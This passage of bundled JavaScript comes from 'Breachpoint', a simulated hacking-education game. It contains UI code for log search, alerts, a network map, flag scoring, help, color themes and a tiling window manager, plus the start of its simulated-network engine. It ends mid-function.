        summary.textContent = `${r.hits.length} matching events${q ? "" : " (showing recent)"}`;
        (q ? hits : w.events.slice(-250)).forEach((e) => result.append(logLine(e, r.hits.includes(e))));
        session2.onLogQuery?.(q, r);
      }
      result.scrollTop = result.scrollHeight;
    };
    const go = () => render(input.value.trim());
    input.addEventListener("keydown", (e) => {
      if (e.key === "Enter") go();
    });
    const node = h(
      "div",
      { class: "logv" },
      h("div", { class: "q" }, input, h("button", { onclick: go }, "Search")),
      h("div", { class: "chips" }, ...chips.map((c3) => h("button", { onclick: () => {
        input.value = c3;
        go();
      } }, c3))),
      summary,
      result
    );
    const off = w.on((e) => {
      if (e.type === "log" && (!last || last)) {
        if (!last) render("");
      }
    });
    render("");
    return { icon: ICON.log, title: "Log Search", sub: "SOC", node, focus: () => input.focus(), dispose: () => off() };
  }
  function logLine(e, hit) {
    const t2 = new Date(e.t);
    const hh = `${String(t2.getHours()).padStart(2, "0")}:${String(t2.getMinutes()).padStart(2, "0")}:${String(t2.getSeconds()).padStart(2, "0")}`;
    return h("div", { class: "le" + (hit ? " hit" : ""), html: `<span class="t">${hh}</span><span class="s">${esc2(e.source)}</span><span>${esc2(e.host)} ${esc2(e.msg)}</span>` });
  }
  function AlertApp(session2, wm2) {
    const w = session2.w;
    const list = h("div", {});
    const node = h("div", { class: "alerts" }, list);
    const empty = h("div", { class: "pad muted tiny" }, "No alerts yet. Detection rules are watching the live logs.");
    list.append(empty);
    const add2 = (a) => {
      empty.remove();
      list.prepend(h("div", { class: "alert " + a.sev }, h("div", { class: "top" }, h("span", { class: "pill " + a.sev }, a.sev.toUpperCase()), h("span", { class: "nm" }, a.rule), a.ip && h("span", { class: "ip" }, a.ip)), linkTerms(h("div", { class: "tip" }, a.tip || ""))));
    };
    w.alerts.forEach(add2);
    const off = w.on((e) => {
      if (e.type === "alert") {
        add2(e.alert);
        wm2.toast(`\u26A0 ${e.alert.rule}${e.alert.ip ? " \u2014 " + e.alert.ip : ""}`, "warn");
      }
    });
    return { icon: ICON.bell, title: "Alerts", sub: "live", node, dispose: () => off() };
  }
  function MapApp(session2, wm2) {
    const w = session2.w;
    const links = h("div", { class: "links", style: {} });
    const node = h("div", { class: "map" });
    const render = () => {
      node.innerHTML = "";
      const hosts = Object.values(w.hosts);
      const W = node.clientWidth || 520, H = node.clientHeight || 360;
      const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg");
      svg.setAttribute("class", "links");
      node.append(svg);
      const you = hosts.filter((x) => x.kind === "you");
      const servers = hosts.filter((x) => x.kind !== "you");
      const pos = {};
      const cx = W / 2;
      you.forEach((hh, i) => pos[hh.name] = [W * 0.5 + (i - (you.length - 1) / 2) * 150, H - 64]);
      servers.forEach((hh, i) => {
        const a = Math.PI * (0.18 + 0.64 * (servers.length === 1 ? 0.5 : i / (servers.length - 1)));
        pos[hh.name] = [cx + Math.cos(a - Math.PI) * Math.min(W, 560) * 0.37, 70 + i % 2 * 36];
      });
      for (const hh of servers) for (const y of you) {
        if (!w.routable(y.ips[0], hh.ips[0]) && !y.ips.some((i) => w.routable(i, hh.ips[0]))) continue;
        const [x1, y1] = pos[y.name], [x2, y2] = pos[hh.name];
        const ln = document.createElementNS(svg.namespaceURI, "line");
        ln.setAttribute("x1", x1);
        ln.setAttribute("y1", y1);
        ln.setAttribute("x2", x2);
        ln.setAttribute("y2", y2);
        ln.setAttribute("class", hh.isolated ? "ln iso" : "ln");
        svg.append(ln);
      }
      for (const hh of hosts) {
        const [x, y] = pos[hh.name] || [cx, H / 2];
        const owned = hh.sessions.some((sx) => /203\.0\.113|198\.51/.test(sx.src)) || hh._owned;
        const cls = "node" + (hh.kind === "you" ? " you" : "") + (hh.down ? " down" : "") + (hh.isolated ? " iso" : "") + (owned ? " owned" : "");
        node.append(h("div", { class: cls, style: { left: x + "px", top: y + "px" } }, h("div", { class: "box", html: roleIcon(hh) }), h("div", { class: "lab" }, hh.name), h("div", { class: "ip" }, hh.ips[0])));
      }
    };
    const off = w.on((e) => {
      if (["hosts", "fw", "isolate", "login", "priv", "svc"].includes(e.type)) render();
    });
    setTimeout(render, 30);
    window.addEventListener("resize", render);
    return { icon: ICON.map, title: "Network Map", sub: "lab", node, focus: render, dispose: () => off() };
  }
  function ScoreApp(session2, wm2) {
    const node = h("div", { class: "score" });
    const render = () => {
      node.innerHTML = "";
      const got = session2.flagsFound;
      node.append(h("div", { class: "pad tiny muted" }, `${got.size} of ${session2.targets.length} flags found. Use  submit FLAG{...}  in the terminal.`));
      session2.targets.forEach((t2) => {
        const has = got.has(t2.flag);
        node.append(h("div", { class: "row score " + (has ? "got" : ""), style: {} }, ICON_span(ICON.flag), h("div", {}, linkTerms(h("div", { class: "fl" }, t2.name)), has ? h("div", { class: "tiny", style: { color: "var(--green)", fontFamily: "var(--mono)" } }, t2.flag) : null), h("span", { class: "st" }, has ? "captured" : "hidden")));
      });
    };
    const off = session2.w.on((e) => {
      if (e.type === "flag") render();
    });
    render();
    return { icon: ICON.flag, title: "Flags", sub: `${session2.flagsFound.size}/${session2.targets.length}`, node, focus: render, dispose: () => off() };
  }
  function HelpApp() {
    const node = h("div", { class: "help-sc" });
    node.innerHTML = `
  <h3>What is this?</h3>
  <p>Breachpoint teaches cybersecurity by letting you <strong>do it</strong>. Everything runs inside a self-contained simulation called <strong>TAyriBox</strong> \u2014 a fake network of fake machines. Nothing you type here can reach a real computer, so you can attack and defend freely and legally.</p>
  <h3>Keyboard</h3>
  <table>
  <tr><td>Super+D / Ctrl+Space</td><td>Open the app launcher</td></tr>
  <tr><td>Super+1..5</td><td>Switch workspace</td></tr>
  <tr><td>Super+Enter</td><td>New terminal</td></tr>
  <tr><td>Super+W</td><td>Close the focused window</td></tr>
  <tr><td>Alt+Tab</td><td>Cycle focus between windows</td></tr>
  <tr><td>Tab (in terminal)</td><td>Auto-complete commands and paths</td></tr>
  <tr><td>Ctrl+C</td><td>Stop a running command</td></tr>
  <tr><td>F1</td><td>Open the glossary</td></tr>
  <tr><td>Ctrl+click (in terminal)</td><td>Explain the word you click</td></tr>
  </table>
  <h3>Colors</h3>
  <p>Click <strong>Theme</strong> at the right end of the top bar to change the colors of the whole app. Your choice is remembered.</p>
  <h3>Words you do not know</h3>
  <p>Click any word with a <span class="gl-sample">dotted line</span> under it for a plain explanation. The <strong>Glossary</strong> has every term and command in one place, with a search box.</p>
  <h3>In the terminal</h3>
  <p>Type <code>help</code> to list every command on the machine, and <code>man nmap</code> (or any command) for how to use it with examples. Start with the <strong>Foundations</strong> missions if the terminal is new to you.</p>
  <h3>Flags</h3>
  <p>Challenges hide a <code>FLAG{...}</code>. When you find one, hand it in with <code>submit FLAG{...}</code>.</p>`;
    node.querySelectorAll("p").forEach((p) => linkTerms(p));
    return { icon: ICON.help, title: "Help", sub: "getting started", node };
  }

  // src/ui/theme.js
  var THEMES = [
    { id: "crimson", name: "Crimson", about: "The original. Black and blood red.", sys: "BlackArch-red" },
    { id: "archblue", name: "Arch Blue", about: "Deep navy with the classic Arch blue.", sys: "Arch-blue" },
    { id: "graphite", name: "Graphite", about: "Soft gray, low glare. Good for long sessions.", sys: "Graphite" },
    { id: "evergreen", name: "Evergreen", about: "Dark forest with moss highlights.", sys: "Evergreen" },
    { id: "daylight", name: "Daylight", about: "Light background for bright rooms.", sys: "Daylight" }
  ];
  var KEY = "bp-theme";
  var known = (id) => THEMES.some((t2) => t2.id === id);
  var listeners = /* @__PURE__ */ new Set();
  var current = THEMES[0].id;
  try {
    const saved = localStorage.getItem(KEY);
    if (known(saved)) current = saved;
  } catch {
  }
  var apply = () => {
    document.documentElement.dataset.theme = current;
    DESKTOP.theme = THEMES.find((t2) => t2.id === current).sys;
    listeners.forEach((f) => f(current));
  };
  apply();
  function onTheme(f) {
    listeners.add(f);
    f(current);
    return () => listeners.delete(f);
  }
  function setTheme(id) {
    if (!known(id) || id === current) return;
    current = id;
    try {
      localStorage.setItem(KEY, id);
    } catch {
    }
    if (document.startViewTransition) document.startViewTransition(apply).finished.catch(() => {
    });
    else apply();
    window.dispatchEvent(new CustomEvent("bp-theme", { detail: id }));
  }
  var rng = (s2) => () => ((s2 = s2 * 16807 % 2147483647) - 1) / 2147483646;
  var n1 = (v) => v.toFixed(1);
  var layer = (pts, k, extra = "") => `<path d="M${pts.map(([x, y]) => `${n1(x)} ${n1(y)}`).join("L")}L1600 900L0 900Z" style="fill:var(--sc${k})${extra}"/>`;
  function ridge(seed, y0, rough, peaks) {
    const r = rng(seed);
    let pts = peaks.map(([x, y]) => [x, y0 - y]);
    for (let d = 0, amp = rough; d < 5; d++, amp *= 0.52) {
      pts = pts.flatMap((p, i) => {
        const q = pts[i + 1];
        return q ? [p, [(p[0] + q[0]) / 2 + (r() - 0.5) * amp * 0.5, (p[1] + q[1]) / 2 + (r() - 0.5) * amp]] : [p];
      });
    }
    return pts;
  }
  function mountains() {
    const r = rng(77);
    let stars = "";
    for (let i = 0; i < 110; i++) stars += `<circle cx="${n1(r() * 1600)}" cy="${n1(r() * r() * 480)}" r="${n1(0.5 + r() * 0.8)}" opacity="${(0.15 + r() * 0.5).toFixed(2)}"/>`;
    return `<g style="fill:var(--sc5)">${stars}</g>` + layer(ridge(5, 700, 60, [[0, 60], [180, 170], [360, 90], [560, 330], [760, 120], [960, 210], [1180, 100], [1390, 250], [1600, 110]]), 1) + layer(ridge(9, 780, 60, [[0, 170], [160, 60], [420, 130], [680, 50], [900, 190], [1120, 370], [1330, 130], [1600, 210]]), 2) + layer(ridge(21, 830, 50, [[0, 60], [250, 200], [470, 70], [760, 130], [1020, 40], [1300, 150], [1600, 60]]), 3) + layer(ridge(34, 880, 34, [[0, 90], [330, 40], [640, 90], [980, 30], [1280, 70], [1600, 110]]), 4);
  }
  function contours() {
    let out = "";
    for (let i = 1; i <= 34; i++) {
      const pts = [];
      for (let k = 0; k < 120; k++) {
        const a = k / 120 * Math.PI * 2, base = 12 + i * 27 + i * i * 0.55;
        const warp = 1 + 0.17 * Math.sin(2 * a + 0.6 + i * 0.05) + 0.09 * Math.sin(3 * a + 1.9 - i * 0.06) + 0.035 * Math.sin(7 * a + i * 0.11);
        pts.push(`${n1(1130 + Math.cos(a) * base * warp * 1.25)} ${n1(330 + Math.sin(a) * base * warp * 0.85)}`);
      }
      out += `<path d="M${pts.join("L")}Z" style="fill:none;stroke:var(--sc1);stroke-width:${i % 5 ? 0.8 : 1.7}" opacity="${i % 5 ? 0.5 : 0.75}"/>`;
    }
    return out;
  }
  function forest() {
    const r = rng(43);
    const trees = (k, ground, size, step, roll) => {
      let d = `M0 900L0 ${ground}`;
      for (let x = -10; x < 1600; x += step * (0.55 + r() * 0.8)) {
        const y = ground + Math.sin(x / 210 + k * 2) * roll, H = size * (0.55 + r() * 0.75), W = H * 0.2, tiers = 6;
        d += `L${n1(x - W)} ${n1(y)}`;
        for (let t2 = 0; t2 < tiers; t2++) {
          const f = 1 - t2 / tiers, g = 1 - (t2 + 1) / tiers;
          d += `L${n1(x - W * f)} ${n1(y - H * t2 / tiers)}L${n1(x - W * g * 0.62)} ${n1(y - H * (t2 + 0.85) / tiers)}`;
        }
        d += `L${n1(x)} ${n1(y - H * 1.06)}`;
        for (let t2 = tiers - 1; t2 >= 0; t2--) {
          const f = 1 - t2 / tiers, g = 1 - (t2 + 1) / tiers;
          d += `L${n1(x + W * g * 0.62)} ${n1(y - H * (t2 + 0.85) / tiers)}L${n1(x + W * f)} ${n1(y - H * t2 / tiers)}`;
        }
        d += `L${n1(x + W)} ${n1(y)}`;
      }
      return `<path d="${d}L1600 900Z" style="fill:var(--sc${k})"/>`;
    };
    return trees(1, 610, 95, 26, 26) + trees(2, 690, 150, 42, 24) + trees(3, 785, 215, 66, 20) + trees(4, 890, 300, 120, 14);
  }
  function dunes() {
    const wave = (y, parts) => Array.from({ length: 81 }, (_, i) => {
      const x = i * 20;
      return [x, y + parts.reduce((s2, [amp, len, ph]) => s2 + amp * Math.sin(x / len + ph), 0)];
    });
    return '<circle cx="1190" cy="330" r="118" style="fill:var(--sc5)"/>' + layer(wave(560, [[44, 230, 0.4], [14, 90, 1]]), 1) + layer(wave(650, [[50, 280, 2.6], [12, 110, 0]]), 2) + layer(wave(745, [[42, 250, 4.6], [14, 120, 2]]), 3) + layer(wave(830, [[34, 300, 1.2], [10, 130, 3]]), 4);
  }
  var SCENES = { archblue: mountains, graphite: contours, evergreen: forest, daylight: dunes };
  var drawn = {};
  var sceneFor = (id) => drawn[id] ??= SCENES[id] ? `<svg viewBox="0 0 1600 900" preserveAspectRatio="xMidYMax slice" aria-hidden="true">${SCENES[id]()}</svg>` : "";
  var ThemePicker = class {
    constructor(onClose) {
      this.onClose = onClose;
      this.btn = h("button", { id: "theme-btn", title: "Change color theme", "aria-haspopup": "dialog", "aria-expanded": "false", onclick: () => this.toggle() }, h("span", { html: ICON.palette }), "Theme");
      this.cards = THEMES.map((t2) => h(
        "button",
        { class: "swatch", "data-theme": t2.id, role: "radio", onclick: () => setTheme(t2.id) },
        h(
          "span",
          { class: "pv" },
          sceneFor(t2.id) ? h("span", { class: "scene", html: sceneFor(t2.id) }) : h("span", { class: "moon" }),
          h("span", { class: "pw", "aria-hidden": "true", html: '<span class="pt"></span><span class="pl"><span class="an-accent">root</span>@<span class="an-green">lab</span> $ nmap</span><span class="pl"><span class="an-green">open</span> <span class="an-dim">22/tcp</span></span><span class="pl"><span class="an-yellow">warn</span> <span class="an-red">alert</span></span>' })
        ),
        h("span", { class: "cap" }, h("b", {}, t2.name, h("span", { html: ICON.check })), h("span", {}, t2.about))
      ));
      this.box = h(
        "div",
        { class: "box", role: "dialog", "aria-label": "Color theme" },
        h("h2", {}, "Color theme"),
        h("p", { class: "lead" }, "Click one to try it. Your choice is saved."),
        h("div", { class: "grid", role: "radiogroup", "aria-label": "Color theme" }, this.cards)
      );
      this.root = h("div", { id: "themes", onmousedown: (e) => {
        if (e.target === this.root) this.hide();
      } }, this.box);
      this.box.addEventListener("keydown", (e) => {
        if (e.key === "Escape") {
          e.preventDefault();
          this.hide();
          return;
        }
        const d = { ArrowRight: 1, ArrowLeft: -1, ArrowDown: 3, ArrowUp: -3 }[e.key];
        const i = this.cards.indexOf(document.activeElement);
        if (d && i >= 0) {
          e.preventDefault();
          const n = Math.min(Math.max(i + d, 0), this.cards.length - 1);
          this.cards[n].focus();
          setTheme(THEMES[n].id);
        }
      });
      onTheme((id) => this.cards.forEach((c3, i) => {
        const on = THEMES[i].id === id;
        c3.setAttribute("aria-checked", String(on));
        c3.tabIndex = on ? 0 : -1;
      }));
    }
    get open() {
      return this.root.classList.contains("show");
    }
    toggle() {
      this.open ? this.hide() : this.show();
    }
    show() {
      this.root.classList.add("show");
      this.btn.setAttribute("aria-expanded", "true");
      this.cards.find((c3) => c3.dataset.theme === current).focus();
    }
    hide() {
      if (!this.open) return;
      this.root.classList.remove("show");
      this.btn.setAttribute("aria-expanded", "false");
      this.onClose?.();
    }
  };

  // src/ui/wm.js
  var WM = class {
    constructor(root) {
      this.root = root;
      this.wss = Array.from({ length: 5 }, () => []);
      this.cur = 0;
      this.focus = null;
      this.launcherItems = [];
      this.barBtns = [];
      this.bar = h("div", { id: "bar" });
      this.desk = h("div", { id: "desk" });
      this.tiles = h("div", { id: "tiles" });
      this.launch = h("div", { id: "launch" });
      this.toasts = h("div", { id: "toasts" });
      this.wall = h("div", { id: "wall" });
      this.desk.append(this.wall, this.tiles, this.toasts, this.launch);
      this.buildWall();
      root.append(this.bar, this.desk);
      this.title = h("div", { class: "title" });
      this.clock = h("div", { class: "clock" }, fmtClock());
      this.trayEls = h("div", { class: "right" });
      this.wsBtns = h("div", { class: "ws" });
      this.bar.append(h("div", { class: "logo" }, h("img", { class: "brandimg", src: "brand.png", alt: "" }), "Breachpoint"), this.wsBtns, this.title, this.trayEls);
      this.themes = new ThemePicker(() => this.focus?.app.focus?.());
      this.desk.append(this.themes.root);
      this.setTray([]);
      this.renderWs();
      setInterval(() => this.clock.textContent = fmtClock(), 15e3);
      this.buildLauncher();
      window.addEventListener("keydown", (e) => this.key(e), true);
      this.launch.addEventListener("mousedown", (e) => {
        if (e.target === this.launch) this.hideLauncher();
      });
    }
    buildWall() {
      const tools = "nmap masscan rustscan hydra medusa john hashcat sqlmap gobuster ffuf dirb feroxbuster wfuzz nikto wpscan nuclei amass subfinder theharvester recon-ng maltego netcat socat tcpdump wireshark tshark ettercap bettercap responder mitm6 impacket crackmapexec evil-winrm mimikatz bloodhound kerbrute enum4linux smbclient smbmap ldapsearch snmpwalk dnsrecon dnsenum fierce whatweb httpx katana hakrawler arjun dalfox xsstrike commix tplmap jwt-tool hashid hash-identifier cewl crunch cupp aircrack-ng reaver wifite kismet bully hcxdumptool macchanger proxychains tor sshuttle chisel ligolo frp msfconsole msfvenom searchsploit exploitdb empire covenant sliver havoc villain pwncat radare2 ghidra gdb pwndbg ltrace strace binwalk volatility autopsy foremost steghide exiftool openvas nessus nexpose lynis chkrootkit rkhunter clamav yara snort suricata zeek fail2ban ufw iptables nftables wireguard hping3 scapy mitmproxy burpsuite zaproxy sqlninja beef setoolkit gophish king-phisher".split(" ");
      const rows2 = [];
      for (let i = 0; i < 90; i++) {
        let line = "", n = 0;
        while (line.length < 260 && n < 18) {
          line += tools[(i * 7 + n * 13) % tools.length] + "  " + (520 + (i * 29 + n * 101) % 480) + ")  ";
          n++;
        }
        rows2.push(line);
      }
      const scene = h("div", { class: "scene" });
      onTheme((id) => {
        scene.innerHTML = sceneFor(id);
      });
      this.wall.append(scene, h("div", { class: "moon" }), h("div", { class: "names", text: rows2.join("\n") }), h("img", { class: "emblem", src: "brand.png", alt: "" }));
    }
    renderWs() {
      this.wsBtns.innerHTML = "";
      this.wss.forEach((ws, i) => {
        if (!ws.length && i !== this.cur && i > 0) return;
        this.wsBtns.append(h("button", { class: i === this.cur ? "active" : "", onclick: () => this.goWs(i) }, h("span", { class: "n" }, String(i + 1)), ws[0]?.tag || (i === 0 ? "main" : "ws")));
      });
    }
    goWs(i) {
      if (i === this.cur) return;
      this.cur = i;
      this.layout();
      this.renderWs();
      const f = this.wss[i][0];
      if (f) this.setFocus(f);
    }
    open(app, { ws = this.cur, tag } = {}) {
      const win = { app, id: Math.random().toString(36).slice(2), tag };
      win.el = this.render(win);
      this.wss[ws].push(win);
      if (ws === this.cur) {
        this.layout();
        this.setFocus(win);
      } else this.renderWs();
      if (app.bindWin) app.bindWin(win);
      return win;
    }
    render(win) {
      const a = win.app;
      const titlebar = h(
        "div",
        { class: "wt" },
        h("span", { class: "ic", html: a.icon }),
        h("span", { class: "nm" }, a.title),
        a.sub && h("span", { class: "sub" }, a.sub),
        h(
          "div",
          { class: "btns" },
          h("button", { title: "Move to next workspace", onclick: (e) => {
            e.stopPropagation();
            this.moveWs(win);
          } }, ICON_span(ICON.grid)),
          h("button", { class: "x", title: "Close", onclick: (e) => {
            e.stopPropagation();
            this.close(win);
          } }, ICON_span(ICON.x))
        )
      );
      const body2 = h("div", { class: "wb" }, a.node);
      const w = h("div", { class: "win", onmousedown: () => this.setFocus(win) }, titlebar, body2);
      win._sub = a.sub ? titlebar.querySelector(".sub") : null;
      return w;
    }
    layout() {
      this.tiles.innerHTML = "";
      const ws = this.wss[this.cur];
      if (!ws.length) {
        this.tiles.style.gridTemplate = "";
        this.tiles.append(this.emptyHint());
        this.title.textContent = "";
        return;
      }
      const n = ws.length;
      let cols = n === 1 ? 1 : n === 2 ? 2 : n <= 4 ? 2 : 3;
      const rows2 = Math.ceil(n / cols);
      this.tiles.style.gridTemplateColumns = `repeat(${cols},1fr)`;
      this.tiles.style.gridTemplateRows = `repeat(${rows2},1fr)`;
      ws.forEach((win) => {
        if (win._sub && win.app.sub !== void 0) win._sub.textContent = win.app.sub;
        this.tiles.append(win.el);
      });
      if (n === 2 && ws.some((x) => x.app.title === "Lesson")) this.tiles.style.gridTemplateColumns = ws[0].app.title === "Lesson" ? "0.82fr 1.18fr" : "1.18fr 0.82fr";
      this.renderWs();
    }
    emptyHint() {
      return h("div", { class: "empty" }, h("img", { class: "brandimg lg", src: "brand.png", alt: "" }), h("div", {}, "Empty workspace"), h("div", { class: "tiny muted" }, "Press ", h("kbd", {}, "Super"), " + ", h("kbd", {}, "D"), " or ", h("kbd", {}, "Ctrl"), "+", h("kbd", {}, "Space"), " to open an app"));
    }
    setFocus(win) {
      this.focus = win;
      this.title.textContent = win ? `${win.app.title}${win.app.sub ? " \u2014 " + win.app.sub : ""}` : "";
      for (const w of this.wss[this.cur]) w.el.classList.toggle("focus", w === win);
      win?.app.focus?.();
    }
    close(win) {
      const ws = this.wss[this.cur];
      const i = ws.indexOf(win);
      if (i < 0) {
        for (const s2 of this.wss) {
          const j = s2.indexOf(win);
          if (j >= 0) s2.splice(j, 1);
        }
        return;
      }
      ws.splice(i, 1);
      win.app.dispose?.();
      this.layout();
      if (this.focus === win) this.setFocus(ws[Math.min(i, ws.length - 1)] || null);
    }
    closeApp(app) {
      for (const s2 of this.wss) {
        const w = s2.find((x) => x.app === app);
        if (w) return this.close(w);
      }
    }
    moveWs(win) {
      const from = this.wss.findIndex((s2) => s2.includes(win));
      const to = (this.cur + 1) % 5;
      this.wss[from].splice(this.wss[from].indexOf(win), 1);
      this.wss[to].push(win);
      this.layout();
      this.setFocus(this.wss[this.cur][0] || null);
      this.toast(`Moved to workspace ${to + 1}`);
    }
    cycle(dir = 1) {
      const ws = this.wss[this.cur];
      if (ws.length < 2) return;
      const i = ws.indexOf(this.focus);
      this.setFocus(ws[(i + dir + ws.length) % ws.length]);
    }
    /* launcher */
    addLaunch(item) {
      this.launcherItems.push(item);
    }
    buildLauncher() {
      this.lInput = h("input", { placeholder: "Type to run \u2014 terminal, lesson, logs, map\u2026", spellcheck: "false" });
      this.lOpts = h("div", { class: "opts" });
      this.launch.append(h("div", { class: "box" }, this.lInput, this.lOpts));
      this.lSel = 0;
      this.lInput.addEventListener("input", () => this.renderLauncher());
      this.lInput.addEventListener("keydown", (e) => {
        const vis = this._lvis || [];
        if (e.key === "Escape") this.hideLauncher();
        else if (e.key === "ArrowDown") {
          e.preventDefault();
          this.lSel = Math.min(this.lSel + 1, vis.length - 1);
          this.renderLauncher(true);
        } else if (e.key === "ArrowUp") {
          e.preventDefault();
          this.lSel = Math.max(this.lSel - 1, 0);
          this.renderLauncher(true);
        } else if (e.key === "Enter") {
          const it = vis[this.lSel];
          if (it) {
            this.hideLauncher();
            it.run(this);
          }
        }
      });
    }
    showLauncher() {
      this.themes.hide();
      this.launch.classList.add("show");
      this.lInput.value = "";
      this.lSel = 0;
      this.renderLauncher();
      this.lInput.focus();
    }
    hideLauncher() {
      this.launch.classList.remove("show");
      this.focus?.app.focus?.();
    }
    renderLauncher(keepSel) {
      const q = this.lInput.value.toLowerCase();
      const vis = this.launcherItems.filter((it) => !it.hide?.() && (it.name.toLowerCase().includes(q) || (it.desc || "").toLowerCase().includes(q)));
      this._lvis = vis;
      if (!keepSel) this.lSel = 0;
      this.lSel = Math.min(this.lSel, Math.max(0, vis.length - 1));
      this.lOpts.innerHTML = "";
      vis.forEach((it, i) => this.lOpts.append(h("div", { class: "opt" + (i === this.lSel ? " sel" : ""), onmouseenter: () => {
        this.lSel = i;
        this.renderLauncher(true);
      }, onclick: () => {
        this.hideLauncher();
        it.run(this);
      } }, h("span", { class: "ic", html: it.icon }), h("span", { class: "nm" }, it.name), h("span", { class: "ds" }, it.desc || ""))));
    }
    toast(text, kind = "") {
      const t2 = h("div", { class: "toast " + kind, html: text });
      this.toasts.append(t2);
      setTimeout(() => {
        t2.style.transition = "opacity .4s";
        t2.style.opacity = "0";
        setTimeout(() => t2.remove(), 400);
      }, kind === "bad" || kind === "warn" ? 5200 : 3200);
    }
    setTray(els) {
      this.trayEls.innerHTML = "";
      els.forEach((e) => this.trayEls.append(e));
      this.trayEls.append(...this.barBtns, this.themes.btn, this.clock);
    }
    /* a permanent button at the right end of the bar, left of Theme */
    addBarButton(btn) {
      btn.classList.add("barbtn");
      this.barBtns.push(btn);
      this.themes.btn.before(btn);
    }
    key(e) {
      const sup = e.metaKey || e.altKey && !e.ctrlKey && e.key.length === 1 && /[0-9dw]/i.test(e.key);
      if (e.ctrlKey && e.code === "Space" || e.metaKey && e.key.toLowerCase() === "d") {
        e.preventDefault();
        this.launch.classList.contains("show") ? this.hideLauncher() : this.showLauncher();
        return;
      }
      if (e.altKey && e.key === "Tab") {
        e.preventDefault();
        this.cycle(e.shiftKey ? -1 : 1);
        return;
      }
      if (e.metaKey && /^[1-5]$/.test(e.key)) {
        e.preventDefault();
        this.goWs(+e.key - 1);
        return;
      }
      if (e.metaKey && e.key === "Enter") {
        e.preventDefault();
        this.launcherItems.find((i) => i.name === "Terminal")?.run(this);
        return;
      }
      if (e.metaKey && e.key.toLowerCase() === "w") {
        e.preventDefault();
        if (this.focus) this.close(this.focus);
        return;
      }
    }
  };

  // src/missions/state.js
  var Progress = class {
    constructor(w) {
      this.w = w;
      this.cmds = [];
      this.flags = /* @__PURE__ */ new Set();
      this.marks = {};
      this.off = w.on((e) => {
        if (e.type === "cmd") this.cmds.push(e);
        if (e.type === "flag" && e.ok) this.flags.add(e.v);
      });
    }
    dispose() {
      this.off?.();
    }
    ran(re) {
      return this.cmds.some((c3) => re.test(c3.line));
    }
    okRan(re) {
      return this.cmds.some((c3) => re.test(c3.line) && c3.code === 0);
    }
    out(re, lineRe) {
      return this.cmds.some((c3) => (!lineRe || lineRe.test(c3.line)) && re.test(strip(c3.out)));
    }
    onHost(name, re) {
      return this.cmds.some((c3) => c3.now?.host === name && re.test(c3.line));
    }
    asUser(name, re) {
      return this.cmds.some((c3) => c3.now?.user === name && (!re || re.test(c3.line)));
    }
    flag(f) {
      return this.flags.has(f);
    }
    file(host, path, re) {
      const c3 = this.w.hosts[host]?.fs.read(path) || "";
      return re ? re.test(c3) : c3;
    }
    conf(host, key) {
      return this.w.hosts[host] ? this.w.hosts[host].parseConf("/etc/ssh/sshd_config")[key.toLowerCase()] : null;
    }
    host(n) {
      return this.w.hosts[n];
    }
    events(re, f) {
      return this.w.events.some((e) => (!f || Object.entries(f).every(([k, v]) => e[k] === v)) && (!re || re.test(e.msg)));
    }
    alert(re) {
      return this.w.alerts.some((a) => re.test(a.rule));
    }
    svcOff(host, n) {
      return this.w.hosts[host] && !this.w.hosts[host].svc[n]?.active;
    }
    banned(host, ip) {
      return this.w.hosts[host]?.fw.bans.has(ip);
    }
  };

  // src/engine/world.js
  var World = class {
    constructor({ speed = 1 } = {}) {
      this.speed = speed;
      this.hosts = {};
      this.dns = {};
      this.events = [];
      this.packets = [];
      this.subs = /* @__PURE__ */ new Set();
      this.listeners = /* @__PURE__ */ new Map();
      this.timers = /* @__PURE__ */ new Set();
      this.evid = 0;
      this.paused = false;
      this.dead = false;
      this.mail = [];
      this.alerts = [];
      this.rules = [];
      this.data = {};
      this.routes = { "10.10.14": ["10.10.10"], "10.10.10": ["10.10.14", "203.0.113", "198.51.100"], "203.0.113": ["10.10.10"], "198.51.100": ["10.10.10"], "10.10.20": ["203.0.113", "198.51.100"] };
    }
    /* ---- events ---- */
    on(fn) {
      this.subs.add(fn);
      return () => this.subs.delete(fn);
    }
    emit(type, data = {}) {
      if (this.dead) return;
      const e = { type, ...data };
      for (const f of [...this.subs]) f(e);
    }
    dispose() {
      this.dead = true;
      this.timers.forEach(clearTimeout);
      this.subs.clear();
    }
    every(ms, fn) {
      let id;
      const go = () => {
        this.timers.delete(id);
        if (this.dead) return;
        id = setTimeout(async () => {
          try {
            if (!this.paused && !this.dead) await fn();
          } catch (e) {
            if (e?.name !== "AbortError") console.error(e);
          }
          go();
        }, ms * this.speed || 20);
        this.timers.add(id);
      };
      go();
      return () => {
        clearTimeout(id);
      };
    }
    after(ms, fn) {
      const id = setTimeout(() => {
        this.timers.delete(id);
        if (!this.dead) fn();
      }, ms * this.speed);
      this.timers.add(id);
    }
    async sleep(ms, signal) {
      let left = ms * this.speed;
      do {
        const step = Math.min(left, 200);
        await new Promise((r) => setTimeout(r, step));
        if (!this.paused) left -= step;
        if (signal?.aborted || this.dead) throw new DOMException("interrupted", "AbortError");
      } while (left > 0);
    }
    /* ---- hosts ---- */
    addHost(def2) {
      const h2 = new Host(this, def2);
      this.hosts[h2.name] = h2;
      for (const n of [h2.name, ...def2.dns || []]) this.dns[n] = h2.ips[0];
      this.emit("hosts");
      return h2;
    }
    removeHost(name) {
      const h2 = this.hosts[name];
      if (!h2) return;
      delete this.hosts[name];
      for (const k in this.dns) if (h2.ips.includes(this.dns[k])) delete this.dns[k];
      this.emit("hosts");
    }
    byIp(ip) {
      return Object.values(this.hosts).find((h2) => h2.ips.includes(ip));
    }
    resolve(name, from) {
      if (name === "localhost") return "127.0.0.1";
      if (isIp(name)) return name;
      const e = from?.fs.read("/etc/hosts").split("\n").map((l) => l.trim().split(/\s+/)).find((a) => a.slice(1).includes(name));
      return e ? e[0] : this.dns[name] || null;
    }
    srcIp(h2, dst) {
      return h2.ips.find((i) => net24(i) === net24(dst)) || h2.ips[0];
    }
    routable(a, b) {
      return a === b || net24(a) === net24(b) || !!this.routes[net24(a)]?.includes(net24(b));
    }
    /* from: Host or raw IP string */
    reach(from, dst, port) {
      let src = typeof from === "string" ? from : null;
      if (dst === "127.0.0.1" && !src) {
        const s3 = from.svcOn(port);
        return { state: s3 ? "open" : "closed", host: from, svc: s3, src: "127.0.0.1" };
      }
      const h2 = this.byIp(dst);
      if (!src) src = from.ips.find((i) => this.routable(i, dst));
      if (!h2 || h2.down || !src || !this.routable(src, dst) || from.isolated) return { state: "unreachable", host: null, src };
      if (h2 === from) {
        const s3 = h2.svcOn(port);
